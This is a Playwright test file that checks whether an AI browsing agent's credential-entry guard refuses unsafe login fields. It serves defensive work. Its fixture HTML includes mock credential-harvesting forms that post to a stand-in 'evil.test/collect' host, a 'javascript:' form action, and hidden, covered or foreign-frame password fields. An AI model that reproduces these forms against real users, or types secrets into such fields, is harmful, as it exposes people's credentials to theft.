import { expect, test, type Frame, type Page } from '@playwright/test';
import {
  entryPage,
  entryRequest,
  type EntryRole,
} from '../../src/providers/agent-browser/entry-check.ts';

const origin = 'https://login.test';

const pages: Record<string, string> = {
  '/good': `<form action="/session" method="post"><input id="user" type="email"><input id="pass" type="password"><button id="go" type="submit">Sign in</button></form>`,
  '/text-password': `<form action="/session"><input id="user" type="email"><input id="pass" type="text"><button id="go">Sign in</button></form>`,
  '/foreign-action': `<form action="https://evil.test/collect"><input id="user" type="email"><input id="pass" type="password"><button id="go">Sign in</button></form>`,
  '/script-action': `<form action="javascript:alert(1)"><input id="pass" type="password"><button id="go">Sign in</button></form>`,
  '/foreign-submit': `<form action="/session"><input id="pass" type="password"><button id="go" formaction="https://evil.test/collect">Sign in</button></form>`,
  '/outside-submit': `<form action="/session"><input id="pass" type="password"></form><button id="go">Sign in</button>`,
  '/other-form-submit': `<form action="/session"><input id="pass" type="password"></form><form action="/other"><button id="go">Sign in</button></form>`,
  '/hidden': `<form action="/session"><input id="pass" type="password" style="display:none"><button id="go">Sign in</button></form>`,
  '/transparent': `<form action="/session"><input id="pass" type="password" style="opacity:0"><button id="go">Sign in</button></form>`,
  '/covered': `<form action="/session"><input id="pass" type="password" style="position:absolute;left:10px;top:10px;width:200px;height:30px"><button id="go">Sign in</button></form><div style="position:absolute;left:0;top:0;width:400px;height:200px;background:#fff"></div>`,
  '/disabled': `<form action="/session"><input id="pass" type="password" disabled><button id="go">Sign in</button></form>`,
  '/username-in-password': `<form action="/session"><input id="user" type="password"><button id="go">Sign in</button></form>`,
  '/step': `<div><input id="user" type="text"><input id="pass" type="password"><button id="go">Sign in</button></div>`,
  '/split-steps': `<div id="a"><input id="user" type="text"></div><div id="b"><input id="pass" type="password"><button id="go">Sign in</button></div><div><input type="text"><input type="text"><input type="text"><input type="text"><input type="text"></div>`,
  '/code-boxes': `<form action="/verify"><input class="c" type="text" maxlength="1"><input class="c" type="text" maxlength="1"><input class="c" type="text" maxlength="1"><input class="c" type="text" maxlength="1"><input class="c" type="text" maxlength="1"><input class="c" type="text" maxlength="1"><button id="go">Verify</button></form>`,
  '/frame-host': `<iframe id="frame" src="/good" style="width:600px;height:300px"></iframe>`,
  '/hidden-frame-host': `<iframe id="frame" src="/good" style="display:none"></iframe>`,
  '/foreign-frame-host': `<iframe id="frame" src="https://other.test/good" style="width:600px;height:300px"></iframe>`,
};

async function serve(page: Page) {
  await page.route(/^https:\/\/(login|other)\.test\//, async (route) => {
    const path = new URL(route.request().url()).pathname;
    await route.fulfill({
      contentType: 'text/html',
      body: `<!doctype html><body style="margin:0">${pages[path] ?? ''}</body>`,
    });
  });
}

async function check(
  where: Page | Frame,
  steps: Array<{ role: EntryRole; selector: string }>,
  fieldOrigin = origin,
) {
  const results: string[] = [];
  for (const [index, step] of steps.entries()) {
    const request = entryRequest(step.role, fieldOrigin, steps.length, index === 0);
    results.push(
      (await where.evaluate(
        `(${entryPage})(document.querySelector(${JSON.stringify(step.selector)}), ${JSON.stringify(request)})`,
      )) as string,
    );
  }
  return results;
}

test.describe('private entry checks the element before a secret goes in', () => {
  test.beforeEach(async ({ page }, info) => {
    test.skip(info.project.name !== 'desktop');
    await serve(page);
  });

  test('a username, a password and a submit button of one form on the approved origin pass', async ({
    page,
  }) => {
    await page.goto(`${origin}/good`);
    expect(
      await check(page, [
        { role: 'username', selector: '#user' },
        { role: 'password', selector: '#pass' },
        { role: 'submit', selector: '#go' },
      ]),
    ).toEqual(['', '', '']);
  });

  test('a small sign-in step without a form passes and fields split across steps do not', async ({
    page,
  }) => {
    await page.goto(`${origin}/step`);
    expect(
      await check(page, [
        { role: 'username', selector: '#user' },
        { role: 'password', selector: '#pass' },
        { role: 'submit', selector: '#go' },
      ]),
    ).toEqual(['', '', '']);
    await page.goto(`${origin}/split-steps`);
    expect(
      await check(page, [
        { role: 'username', selector: '#user' },
        { role: 'password', selector: '#pass' },
      ]),
    ).toEqual(['', 'split']);
  });

  test('a password only goes into a password field and a username never into one', async ({
    page,
  }) => {
    await page.goto(`${origin}/text-password`);
    expect(await check(page, [{ role: 'password', selector: '#pass' }])).toEqual(['not_password']);
    await page.goto(`${origin}/username-in-password`);
    expect(await check(page, [{ role: 'username', selector: '#user' }])).toEqual(['wrong_type']);
  });

  test('a form that sends somewhere else refuses the field and the submit button', async ({
    page,
  }) => {
    await page.goto(`${origin}/foreign-action`);
    expect(await check(page, [{ role: 'password', selector: '#pass' }])).toEqual(['action_origin']);
    await page.goto(`${origin}/script-action`);
    expect(await check(page, [{ role: 'password', selector: '#pass' }])).toEqual(['action_origin']);
    await page.goto(`${origin}/foreign-submit`);
    expect(
      await check(page, [
        { role: 'password', selector: '#pass' },
        { role: 'submit', selector: '#go' },
      ]),
    ).toEqual(['', 'action_origin']);
  });

  test('a submit button outside the form of the fields is refused', async ({ page }) => {
    for (const path of ['/outside-submit', '/other-form-submit']) {
      await page.goto(`${origin}${path}`);
      expect(
        await check(page, [
          { role: 'password', selector: '#pass' },
          { role: 'submit', selector: '#go' },
        ]),
      ).toEqual(['', 'submit_elsewhere']);
    }
  });

  test('hidden, transparent, covered and disabled fields are refused', async ({ page }) => {
    const expected: Record<string, string> = {
      '/hidden': 'hidden',
      '/transparent': 'hidden',
      '/covered': 'covered',
      '/disabled': 'not_editable',
    };
    for (const [path, reason] of Object.entries(expected)) {
      await page.goto(`${origin}${path}`);
      expect(await check(page, [{ role: 'password', selector: '#pass' }]), path).toEqual([reason]);
    }
  });

  test('split code boxes of one form pass together', async ({ page }) => {
    await page.goto(`${origin}/code-boxes`);
    const steps = Array.from({ length: 6 }, (_, index) => ({
      role: 'code' as const,
      selector: `.c:nth-of-type(${index + 1})`,
    }));
    expect(await check(page, [...steps, { role: 'submit', selector: '#go' }])).toEqual(
      Array(7).fill(''),
    );
  });

  test('a visible same-origin frame passes and a hidden or foreign frame is refused', async ({
    page,
  }) => {
    await page.goto(`${origin}/frame-host`);
    const inner = page.frames().find((frame) => frame.url().endsWith('/good'))!;
    expect(await check(inner, [{ role: 'password', selector: '#pass' }])).toEqual(['']);
    await page.goto(`${origin}/hidden-frame-host`);
    const hidden = page.frames().find((frame) => frame.url().endsWith('/good'))!;
    expect(await check(hidden, [{ role: 'password', selector: '#pass' }])).toEqual(['frame']);
    await page.goto(`${origin}/foreign-frame-host`);
    const foreign = page.frames().find((frame) => frame.url().startsWith('https://other.test'))!;
    expect(await check(foreign, [{ role: 'password', selector: '#pass' }], origin)).toEqual([
      'frame',
    ]);
  });
});
